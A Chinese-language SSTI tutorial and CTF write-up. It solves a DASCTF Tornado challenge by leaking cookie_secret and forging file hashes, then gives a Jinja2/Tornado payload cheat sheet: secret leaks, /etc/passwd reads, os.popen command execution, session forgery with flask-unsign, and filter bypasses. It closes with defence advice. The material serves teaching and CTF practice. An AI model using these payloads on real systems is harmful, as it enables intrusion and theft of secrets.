# SSTI 漏洞深度解析与 DASCTF 实战笔记

> 这份笔记从零讲解 **服务端模板注入（Server-Side Template Injection, SSTI）**，并结合一道真实的 DASCTF Web 题目完整走通利用链，最后做全面的知识拓展。

---

## 目录

1. [什么是 SSTI](#一什么是-ssti)
2. [SSTI 的成因（为什么会有这个漏洞）](#二ssti-的成因为什么会有这个漏洞)
3. [SSTI 的完整利用流程](#三ssti-的完整利用流程)
4. [实战：DASCTF 题目完整解析](#四实战dasctf-题目完整解析)
5. [Tornado 模板引擎的 SSTI 利用](#五tornado-模板引擎的-ssti-利用)
6. [SSTI 进阶：获取敏感信息 / 读文件 / RCE](#六ssti-进阶获取敏感信息--读文件--rce)
7. [SSTI 利用方法速查（payload 大全）](#七ssti-利用方法速查payload-大全)
8. [SSTI 的绕过技巧](#八ssti-的绕过技巧)
9. [SSTI 的防御与修复](#九ssti-的防御与修复)
10. [总结](#十总结)

---

## 一、什么是 SSTI

**SSTI（Server-Side Template Injection，服务端模板注入）** 是攻击者将恶意代码注入到服务端模板引擎中，使其渲染时执行这段代码，从而读取敏感数据、执行系统命令、甚至获得服务器控制权的漏洞。

### 一句话本质

> **用户输入被当成了「代码」而非「数据」拼进模板引擎执行。**

### 通俗类比

想象一个填空模板：
```
亲爱的 {姓名}，欢迎参加活动！
```
- 正常情况下 `{姓名}` 被替换成用户提交的字符串（如「张三」）。
- 如果处理不当，用户提交的是模板语法代码（如 `{{7*7}}`），服务器渲染时把它当成指令执行，漏洞就产生了。

---

## 二、SSTI 的成因（为什么会有这个漏洞）

### 2.1 根本原因：数据被当成了代码

所有注入类漏洞（SQL、SSTI、XSS、命令注入）的共同根源：
> **没有区分「数据（Data）」和「代码（Code）」**。

用户输入本应是「数据」，但系统把它拼进了一段会被解释执行的代码里，使其「跨界」成了可执行代码。

### 2.2 代码层面：错误写法 vs 正确写法

以 Python Flask + Jinja2 为例：

**❌ 错误写法（中招）**
```python
from flask import Flask, request, render_template_string

@app.route('/error')
def error():
    msg = request.args.get('msg', 'Error')
    template = "Error page: " + msg       # ← 用户输入被直接拼进模板字符串
    return render_template_string(template)  # 把拼接后的字符串当模板渲染
```
- 传 `msg=Hello` → 模板变 `Error page: Hello`，正常。
- 传 `msg={{7*7}}` → 模板变 `Error page: {{7*7}}`，Jinja2 当**表达式执行**，输出 `49`。

**✅ 正确写法（安全）**
```python
@app.route('/error')
def error():
    msg = request.args.get('msg', 'Error')
    # 模板结构固定，用户输入只作为变量传入，绝不拼接进模板字符串
    return render_template_string("Error page: {{ msg }}", msg=msg)
```
用户传 `{{7*7}}`，只会原样显示字符串，不执行。

### 2.3 为什么会写错？（历史与习惯）

1. **捷径心理**：图省事用字符串拼接 + `render_template_string`，不用正规模板 + 变量传参。
2. **不理解**：误以为 `render_template_string` 只是「拼一段字」，不知道它会把内容**解析成代码**。
3. **默认信任用户输入**：把 URL 参数、表单值当成可信数据。
4. **缺乏输入校验**：对 `msg` 无任何白名单过滤。
5. **框架 API 风险**：`render_template_string` 本为「渲染动态生成的模板」而设计，一旦使用就等于开放「让代码控制模板」的能力。

---

## 三、SSTI 的完整利用流程

```
发现入口 → 确认引擎 → 判断可利用 → 升级（读文件 → RCE）
```

### 4.1 第一步：找到注入点

找「会把输入拼进页面」的参数：
- URL 参数：`?name=`、`?msg=`、`?template=`、`?content=` 等。
- 请求体、Cookie、Header 中会被渲染回页面的内容。

### 4.2 第二步：确认存在 SSTI

用数学表达式探测，看引擎是否执行你的代码：

| 提交内容 | 期望回显 | 引擎 |
|---------|---------|------|
| `{{7*7}}` | 49 | Jinja2 / Twig / Nunjucks |
| `${7*7}` | 49 | Freemarker |
| `<%= 7*7 %>` | 49 | ERB（Ruby） |
| `#{7*7}` | 49 | Ruby/Slim |
| `{{7*'7'}}` | `7777777` | Jinja2（字符串重复） |

**关键判断**：若 `{{7*7}}` 返回 `49`（而非原样打印），说明模板引擎把输入当代码执行 → 存在 SSTI。

### 4.3 判断 SSTI 的系统方法论（如何确认是不是 SSTI）

判断 SSTI 的核心：**看服务器是否「执行」了你提交的模板语法，而不是原样显示。**

**① 确认输入被渲染进页面（能否触发点）**
先确认你的输入会不会被回显/处理：
```
?msg=Hello   → 回显 Hello？   → 输入被放进了页面（有利用可能）
?msg=        → 回显空/默认值？
```
普通字符串能回显，说明参数确实被渲染/使用了。

**② 探测模板引擎（最关键）**
用数学表达式试探，看引擎是否把你的输入当**表达式执行**：

| 输入 | 执行响应 | 引擎 |
|------|---------|------|
| `{{7*7}}` | 49 | Jinja2 / Twig / Nunjucks |
| `${7*7}` | 49 | Freemarker |
| `<%= 7*7 %>` | 49 | ERB（Ruby） |
| `#{7*7}` | 49 | Ruby/Slim |
| `{{7*'7'}}` | `7777777` | Jinja2（字符串重复） |

- ✅ 返回 `49`（而非原样打印）→ 引擎执行了你的代码 → **存在 SSTI**
- ❌ 原样显示 `{{7*7}}` → 没执行；可能是普通字符串拼接或没用模板引擎

**③ 排除混淆项（避免误判）**

| 现象 | 可能原因 |
|------|---------|
| 提交 `{{7*7}}` 变 `ORZ` / 固定提示 | 被**过滤/拦截**，或走了别的条件分支 |
| 提交 `<script>alert(1)</script>` 弹窗 | 是 **XSS**（浏览器执行），非 SSTI |
| 普通字符串正常回显，但 `{{` 一加就变 `ORZ` | 花括号被**过滤**，非模板执行 |

> **实战提醒**：`?msg=Hello` 回显 `Hello` 但 `{{7*7}}` 变 `ORZ`，这是一个「假阴性」信号 —— 说明花括号可能被拦截，真正的模板执行点在别处，或需要绕过（参考第八节）。

**④ 验证可利用性**
若 `{{7*7}}` 返回 `49`，用更有信息量的输入确认：
```jinja
{{config}}                # 读配置
{{handler.settings}}      # Tornado 读取应用配置（本题突破口）
```
能读出 `config` / `handler.settings` 等敏感数据 → **确认可利用，且为高危 SSTI**。

**⑤ 判断执行位置（客户端 vs 服务端）**
- **服务端模板渲染**（Jinja2/Twig/Tornado）→ 能读服务端数据、RCE，典型高危害 SSTI。
- **客户端模板渲染**（某些 JS 前端模板）→ 偏向 XSS，危害不同。
- 方法：看能否执行**需要服务器能力**的代码（读服务器文件、执行系统命令成功）→ 说明是服务端 SSTI。

### 4.4 第三步：确认引擎并逐步升级

以 Jinja2 / Flask 为例（最常见）：
```jinja
{{7*7}}                                   # 确认是 Jinja2/Twig
{{ config }}                              # 读取应用配置（可能泄露密钥）
{{ config.items() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   # 枚举子类找可用功能
{{ get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read() }}  # 读文件
{{ cycler.__init__.__globals__.os.popen('id').read() }}   # 执行系统命令
```

---

## 四、实战：DASCTF 题目完整解析

> 靶场地址：`http://fc6166470db1b8ab80cc678d.http-ctf2.dasctf.com/`
> 考察技术栈：Tornado 模板 + MD5 签名校验

### 5.1 信息收集（dirsearch）

```
$ dirsearch -u http://fc6166470db1b8ab80cc678d.http-ctf2.dasctf.com/

[17:57:22] 200 - 87B - /error
[17:57:22] 200 -  6KB - /favicon.ico
[17:57:22] 301 -  0B - /file  ->  /error?msg=Error
[17:57:23] 200 -  2B - /health
```

**关键线索**：`/file -> /error?msg=Error` 说明 `/file` 会跳转到带 `?msg=` 参数的 `/error` 页。

### 5.2 访问首页，发现三个文件链接

首页 `/` 暴露了三个可下载文件，均带 `filename` 和 `filehash` 参数：

```html
<a href="/file?filename=/flag.txt&filehash=dea43733510b65c4917eb3312e06f9ce">/flag.txt</a>
<a href="/file?filename=/welcome.txt&filehash=543542bfd98c15f64aa4efeba3eebf62">/welcome.txt</a>
<a href="/file?filename=/hints.txt&filehash=91be29246386410d3948e3a05516ce69">/hints.txt</a>
```

### 5.3 读取 hints.txt 拿到算法提示

```
/hints.txt
md5(cookie_secret+md5(filename))
```

**题目核心逻辑**：
```
filehash = md5( cookie_secret + md5(filename) )
```

### 5.4 SSTI 泄露 cookie_secret

在 `/error?msg=` 参数上测试发现 SSTI（Tornado 引擎），拿到应用配置：

```
?msg={{ handler.settings }}
```

**回显：**
```
{'autoreload': True, 'compiled_template_cache': False, 'cookie_secret': '9142bc93-fd03-47c9-8e33-55a2a99c67ad'}
```

**拿到关键密钥**：`cookie_secret = 9142bc93-fd03-47c9-8e33-55a2a99c67ad`

### 5.5 验证 filehash 算法

用已知文件反推，验证算法正确（用 Python / PowerShell 计算）：

```
cookie_secret = "9142bc93-fd03-47c9-8e33-55a2a99c67ad"

def md5(s): return hashlib.md5(s.encode()).hexdigest()

# welcome.txt, filename = /welcome.txt
md5(cookie_secret + md5("/welcome.txt")) == 543542bfd98c15f64aa4efeba3eebf62  ✅

# hints.txt, filename = /hints.txt
md5(cookie_secret + md5("/hints.txt"))   == 91be29246386410d3948e3a05516ce69  ✅

# flag.txt, filename = /flag.txt
md5(cookie_secret + md5("/flag.txt"))    == dea43733510b65c4917eb3312e06f9ce  ✅
```

**结论**：算法确认无误，由于 `cookie_secret` 已泄露，可以离线伪造**任意文件名**的合法 filehash。

### 5.6 追踪真实 flag 路径

访问 `/file?filename=/flag.txt&filehash=dea43733510b65c4917eb3312e06f9ce`：

```
/flag.txt
flag in /fllllllllllllag
```

**关键：真正的 flag 文件在 `/fllllllllllllag`（不是 `/flag.txt`）。**

### 5.7 计算 /fllllllllllllag 的 filehash 并读取

```
filename = /fllllllllllllag
inner    = md5("/fllllllllllllag") = 3bf9f6cf685a6dd8defadabfb41a03a1
filehash = md5(cookie_secret + inner) = b2da18067615cc52ba1b18645d6ccd2a
```

访问：
```
/file?filename=/fllllllllllllag&filehash=b2da18067615cc52ba1b18645d6ccd2a
```

**拿到 flag：**

```
/fllllllllllllag
CTF2{5a8aa64e-0b84-4e68-897e-9903e591a000}
```

### 5.8 本题的完整利用链

```
信息收集(dirsearch发现/file)
   → 首页暴露带filename+filehash的文件链接
   → hints.txt泄露算法: md5(cookie_secret + md5(filename))
   → SSTI: {{ handler.settings }} 泄露 cookie_secret
   → 验证算法
   → /flag.txt 提示真实路径 /fllllllllllllag
   → 离线伪造 /fllllllllllllag 的 filehash
   → 读取得到 flag
```

### 5.9 本题考察的知识点

| 环节 | 知识点 |
|------|--------|
| SSTI | `{{ handler.settings }}` 泄露配置，拿到 `cookie_secret` |
| MD5 签名校验 | 文件读取需要 `md5(cookie_secret + md5(filename))` 签名 |
| 哈希可预测 | `cookie_secret` 泄露后，任意文件名的合法签名都能离线伪造，绕过文件读取校验 |

**一句话洞见**：这道题的核心是 **`cookie_secret` 不应通过模板 `handler.settings` 暴露出来**。SSTI 本身只泄露了密钥，但密钥泄露最终导致了「任意文件读取」。

---

## 五、Tornado 模板引擎的 SSTI 利用

Tornado 是 Python 的异步 Web 框架，自带模板引擎（`{{ }}` / `{% %}` 语法），是本题的技术栈。

### 6.1 Tornado 模板特点

| 特性 | Tornado |
|------|---------|
| 表达式 | `{{ ... }}` |
| 语句 | `{% ... %}` |
| 转义 | 默认会转义，但 `{% raw %}` 不转义 |
| 对象访问 | 允许点号和索引访问属性/字典 |

**最关键**：Tornado 模板渲染时会把当前 `Handler` 实例和 `request` 对象暴露给模板上下文，这是 SSTI 利用的入口。

### 6.2 Tornado 可访问的上下文对象

```jinja
{{ request }}                       # 当前请求
{{ request.cookies }}               # 请求里的 Cookie
{{ request.arguments }}             # 请求参数
{{ handler }}                       # 当前 Handler 实例
{{ handler.request }}               # 同样的 request
{{ handler.settings }}              # 应用 settings（可能含 cookie_secret）★本题入口
{{ handler.application }}           # 应用实例
{{ handler.settings['cookie_secret'] }}  # 单独取密钥
```

### 6.3 Tornado 经典 RCE 利用链

```jinja
# 通过 handler 的 globals 拿 builtins，执行命令
{{ handler.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}

# 枚举子类找 warnings.catch_warnings（经典链与 Jinja2 类似）
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ ''.__class__.__mro__[1].__subclasses__()[索引].__init__.__globals__['__builtins__']['__import__']('os').popen('ls').read() }}
```

### 6.4 Tornado 上使用 SSTI 获取 Cookie / 密钥

1. **拿 `cookie_secret`（最重要）**：`{{ handler.settings['cookie_secret'] }}` —— 用于签名 Cookie 的密钥。
2. **伪造签名 Cookie**：Tornado 的 `set_secure_cookie` 用 `cookie_secret` 对 cookie 做 HMAC 签名。拿到 `cookie_secret` 后可构造任意合法签名 Cookie。
3. **读取原始 Cookie**：`{{ request.cookies }}` 读出浏览器发来的 Cookie。

---

## 六、SSTI 进阶：获取敏感信息 / 读文件 / RCE

### 6.1 读取请求 / Cookie（服务端 SSTI）

```jinja
{{ request.cookies }}                     # 服务端收到的 Cookie
{{ request.cookies.get('session') }}
{{ url_for.__globals__['request'].cookies }}
```

### 6.2 读取服务端 session / secret_key（高价值）

```jinja
{{ config }}                              # 可泄露 SECRET_KEY
{{ config['SECRET_KEY'] }}
{{ self.__init__.__globals__['os'].environ }}         # 环境变量里的密钥
{{ request.application.__globals__['__builtins__']['__import__']('os').popen('env').read() }}
```

**拿到 SECRET_KEY 的意义**：Flask 的 session 是客户端存储 + 服务端用 SECRET_KEY 签名。有了 SECRET_KEY，可用 `flask-unsign` 离线伪造任意用户 session（如 admin）：
```bash
flask-unsign --sign --cookie "{'user': 'admin'}" --secret '你的secret_key'
```

### 6.3 命令执行（RCE）读文件

```jinja
{{ cycler.__init__.__globals__.os.popen('env').read() }}              # 环境变量
{{ cycler.__init__.__globals__.os.popen('cat /flag').read() }}        # 读 flag
{{ cycler.__init__.__globals__.os.popen('cat /app/config.py').read() }} # 配置文件
{{ cycler.__init__.__globals__.os.popen('ls -la /').read() }}         # 列目录
{{ cycler.__init__.__globals__.os.popen('find / -name "*flag*" 2>/dev/null').read() }}
```

### 6.4 自动化工具

- **Tplmap**：SSTI 自动化检测工具（类似 SQLMap 之于 SQL 注入）。
  ```bash
  python tplmap.py -u "http://.../error?msg=INJECT"
  ```
  能自动识别引擎、尝试读文件、执行命令。

---

## 七、SSTI 利用方法速查（payload 大全）

> 本节按「目标」分类整理 SSTI 的常用 payload，分引擎标注，方便做题时直接查阅、按需取用。

### 7.0 利用总思路：逐步升级

```
探测确认 → 信息泄露(读配置/请求) → 读文件 → 伪造身份 → RCE(命令执行) → 提权/读flag
```
每一层都建立在上一层之上，拿到更多权限和信息才能进入下一层。

### 7.1 信息泄露（最基础）

读取模板上下文暴露的敏感对象：

```jinja
{{ config }}                        # 应用配置
{{ handler.settings }}              # Tornado 配置（可能泄露 cookie_secret）
{{ request }}                       # 当前请求
{{ self }}                          # 当前模板对象
{{ ''.__class__.__mro__ }}          # 类继承链，探测能力边界
{{ settings }}                      # 框架配置
```
**目标**：找密钥（cookie_secret、SECRET_KEY）、找可用对象、判断引擎。

### 7.2 读取请求 / Cookie

```jinja
{{ request.cookies }}                # 服务端收到的 Cookie
{{ request.cookies.get('session') }}
{{ request.headers }}                # 请求头
{{ url_for.__globals__['request'].cookies }}
```

### 7.3 读取服务端 session / 密钥（高价值）

```jinja
{{ config['SECRET_KEY'] }}
{{ handler.settings['cookie_secret'] }}
{{ self.__init__.__globals__['os'].environ }}   # 环境变量里的密钥
```
拿到密钥后，可用工具离线伪造任意用户身份：
```bash
flask-unsign --sign --cookie "{'user': 'admin'}" --secret '你的secret_key'
```

### 7.4 读文件（信息泄露升级）

**Jinja2：**
```jinja
{{ get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[索引].__init__.__globals__['__builtins__']['open']('/etc/passwd').read() }}
```
**Tornado：**
```jinja
{{ handler.__init__.__globals__['__builtins__']['open']('/etc/passwd').read() }}
```

### 7.5 命令执行（RCE，最高危害）

拿到 `__builtins__` 里的 `__import__` 后调用 `os` / `subprocess` 执行系统命令。

**经典链（`__mro__` + `__subclasses__` 枚举）：**
```jinja
{{ ''.__class__.__mro__[1].__subclasses__() }}   # 枚举所有子类
# 找 <class 'warnings.catch_warnings'> 或 <class '..._frozen_importlib.BuiltinImporter'> 的索引
{{ ''.__class__.__mro__[1].__subclasses__()[索引].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}
```

**更简洁的可用对象链：**
```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}                                          # Jinja2
{{ handler.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}        # Tornado
{{ config.__class__.__init__.__globals__['os'].popen('ls').read() }}
```

**常用 RCE 命令：**
```jinja
...popen('id').read()                        # 当前用户
...popen('cat /flag').read()                 # 读 flag（CTF 常见）
...popen('ls -la /').read()                  # 列目录
...popen('find / -name "*flag*" 2>/dev/null').read()
...popen('cat /etc/passwd').read()           # 读系统用户文件
...popen('env').read()                       # 环境变量
...popen('cat /app/config.py').read()        # 读源码配置（找密钥/隐藏逻辑）
```

### 7.6 组合利用（结合其他漏洞）

- **读源码** → 发现更多隐藏接口 / 注入点。
- **拿密钥伪造 session** → 登录绕过 / 提权。
- **RCE 种 shell** → 持续控制（写 webshell、反弹 shell）。
- **读数据库配置** → 配合 SQL 类利用。

### 7.7 利用时的关键技巧

- **`{{7*7}}` 先探测引擎** → 不同引擎 payload 不同。
- **`__subclasses__` 需要找索引** → 用浏览器/脚本枚举，确定哪个类可访问 `os` / `file`。
- **Tornado 尽量直接访问 `handler` / `request`**，往往比 `__subclasses__` 枚举更省事。
- **遇到过滤**（关键词、`__`、空格、花括号被禁），参考下一节「绕过技巧」。

### 7.8 自动化工具

- **Tplmap**：SSTI 自动化检测工具（类似 SQLMap 之于 SQL 注入）。
  ```bash
  python tplmap.py -u "http://.../error?msg=INJECT"
  ```
  能自动识别引擎、尝试读文件、执行命令。

---

## 八、SSTI 的绕过技巧

很多题目会过滤关键词（`config`、`os`、`class`、`__`、空格、`{}` 等）。常见绕过手段：

| 过滤 | 绕过方式 |
|------|---------|
| 关键词被过滤 | 用拼接：`'os'|join`、`request['__cla'+'ss__']`、`{%print(...)%}` 搭配 |
| 双下划线 `__` | `{{()|attr(request.args.a)|attr(request.args.b)}}`，用参数传 |
| 花括号被过滤 | 改用 `{% ... %}` 语句标签 |
| 空格被过滤 | 用 `{{1+1}}`（无空格），或用 `/**/`、`%09`(Tab)、`~` |
| URL 编码 | 用 `%7B%7B`(`{{`)/`%7D%7D`(`}}`) |

---

## 九、SSTI 的防御与修复

1. **绝不拼接**：不要将用户输入直接拼进模板字符串，用模板引擎的参数绑定（context）机制传值。
2. **输入校验**：对用户输入做白名单校验 / 转义。
3. **沙箱限制**：用沙箱限制模板引擎能访问的对象和函数。
4. **权限最小化**：不要把 `handler`、`request`、`config` 等敏感对象完整暴露给模板上下文。
5. **及时升级**：升级模板引擎版本，修补已知漏洞。
6. **不要泄露 secret_key**：`cookie_secret` / `SECRET_KEY` 这类密钥绝不能被模板输出。

---

## 十、总结

### 核心认知

> **所有注入类漏洞的共同根源是「把不可信的用户输入当作可执行的代码」。SSTI 是其中把输入当作「模板代码」执行的那一类，攻击面在服务器端。**

### SSTI 利用四步（通用）

1. **找注入点**：找会回显用户输入的参数。
2. **确认引擎**：用 `{{7*7}}` 等表达式探测。
3. **探测可利用点**：读 `config` / `handler.settings` 等敏感上下文。
4. **逐步升级**：读文件 → 拿密钥 → 伪造身份 → RCE。

### 本题的启示

**泄露的密钥比直接 RCE 更致命。** 本题只通过 SSTI 泄露了 `cookie_secret`，但配合「签名算法可预测」这一特点，最终达成了任意文件读取并获取 flag。真正的安全教训是：**敏感配置（尤其是签名密钥）绝不能通过模板暴露给攻击者**。

---

## 附录：安全声明

> ⚠️ **本笔记所有内容仅用于合法的 CTF 比赛、自建靶场、或有明确书面授权的安全测试。** 在未授权的真实目标上实施上述任何技术均属违法行为。学习安全测试请务必在合法授权的环境（如 DASCTF、自建 VM、DVWA、Vulhub 等靶场）中进行。
